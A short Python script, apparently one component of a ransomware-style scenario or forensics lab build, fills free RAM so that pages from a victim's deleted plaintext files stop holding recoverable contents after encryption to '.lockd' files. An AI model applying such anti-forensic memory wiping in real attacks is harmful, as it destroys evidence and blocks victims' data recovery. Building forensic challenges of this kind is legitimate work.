"""Overwrites free RAM so pages freed earlier (the deleted plaintext files) no longer hold their old contents.

Touching each page makes the kernel hand over a freshly zeroed page. This pushes the
kernel into reclaim, so build.sh reads the victim's files again afterwards to put the
.lockd files back in the page cache.
"""

MARGIN = 48 << 20
PAGE = 4096

with open("/proc/meminfo") as f:
    free = next(
        int(line.split()[1]) * 1024 for line in f if line.startswith("MemFree:")
    )
size = max(free - MARGIN, 0)
buf = bytearray(size)
for i in range(0, size, PAGE):
    buf[i] = 1
print(f"overwrote {size >> 20} MiB of free memory")
